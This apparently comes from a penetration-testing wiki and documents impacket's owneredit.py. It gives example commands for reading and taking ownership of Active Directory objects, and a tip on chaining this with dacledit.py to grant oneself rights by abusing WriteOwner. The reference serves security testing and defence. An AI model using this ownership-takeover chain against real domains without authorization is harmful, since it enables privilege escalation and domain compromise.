---
authors: ShutdownRepo
category: impacket
---

# owneredit.py

[owneredit.py](https://github.com/fortra/impacket/blob/master/examples/owneredit.py) reads and edits the **owner** of an Active Directory object over LDAP. Taking ownership of an object implicitly grants the right to rewrite its DACL, so `owneredit.py` is typically used right before [dacledit.py](dacledit.py.md) to abuse a `WriteOwner` right ([owner-based abuse](https://www.thehacker.recipes/ad/movement/dacl/grant-ownership)).

## Common options

<!--@include: ./_auth-options.md-->

<!--@include: ./_ldap-options.md-->

## Specificities

The authenticated principal is the positional `domain.local/username[:password]`.

* `-new-owner` / `-new-owner-sid` / `-new-owner-dn`: the principal to set as the new owner.
* `-target` / `-target-sid` / `-target-dn`: the object whose owner is read or changed.
* `-action`: `read` (default) or `write`.

```bash
# Read the current owner of a target object
owneredit.py -action read -target "target_object" -dc-ip "$DC_IP" "DOMAIN/user:password"

# Set a controlled principal as the new owner (requires WriteOwner over the target)
owneredit.py -action write -new-owner "controlled_user" -target "target_object" -dc-ip "$DC_IP" "DOMAIN/user:password"
```

> [!TIP]
> Typical chain: `owneredit.py -action write` to take ownership, then [dacledit.py](dacledit.py.md) `-action write` to grant yourself a useful right over the same object.
